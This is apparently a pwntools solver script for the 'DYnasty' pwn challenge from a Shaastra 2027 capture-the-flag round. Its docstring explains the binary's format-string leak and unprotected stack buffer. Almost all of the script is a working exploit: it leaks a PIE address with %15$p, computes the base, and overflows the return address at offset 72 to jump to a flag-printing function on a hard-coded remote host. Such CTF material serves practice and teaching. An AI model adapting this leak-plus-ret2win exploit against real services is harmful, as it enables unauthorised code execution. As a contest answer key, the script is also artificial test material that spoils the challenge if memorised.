#!/usr/bin/env python3
"""DYnasty (pwn) solver - Shaastra 2027 Round 2.

Binary (ELF64 PIE, not stripped): prompts twice.
  vuln(): scanf("%s", buf@rbp-0x40); printf(buf); scanf("%s", buf@rbp-0x40)
  pf():   system("cat D_A_flag.txt")  (win)

Vulns: (1) printf(buf) is a format-string leak. (2) second scanf overflows
(64-byte buffer, no canary) => ret overwrite at offset 72.
Leak PIE via %15$p (main return-site), compute base, ret2win to pf (+ret gadget).
"""
from pwn import *

context.log_level = "warning"

def solve(host="34.100.195.217", port=5000):
    r = remote(host, port)
    r.recvuntil(b"Enter input:")
    r.sendline(b"%15$p")
    data = r.recvuntil(b"Enter input again:")
    leak = int(re.search(rb"0x[0-9a-f]+", data).group(0), 16)
    base = leak - 0x120c
    ret = base + 0x101a
    pf = base + 0x1169
    r.sendline(b"A" * 72 + p64(ret) + p64(pf))
    out = r.recvall(timeout=3).decode(errors="ignore")
    r.close()
    m = re.search(r"Shaastra\{[^}]+\}", out)
    print(out.strip())
    return m.group(0) if m else None

if __name__ == "__main__":
    solve()
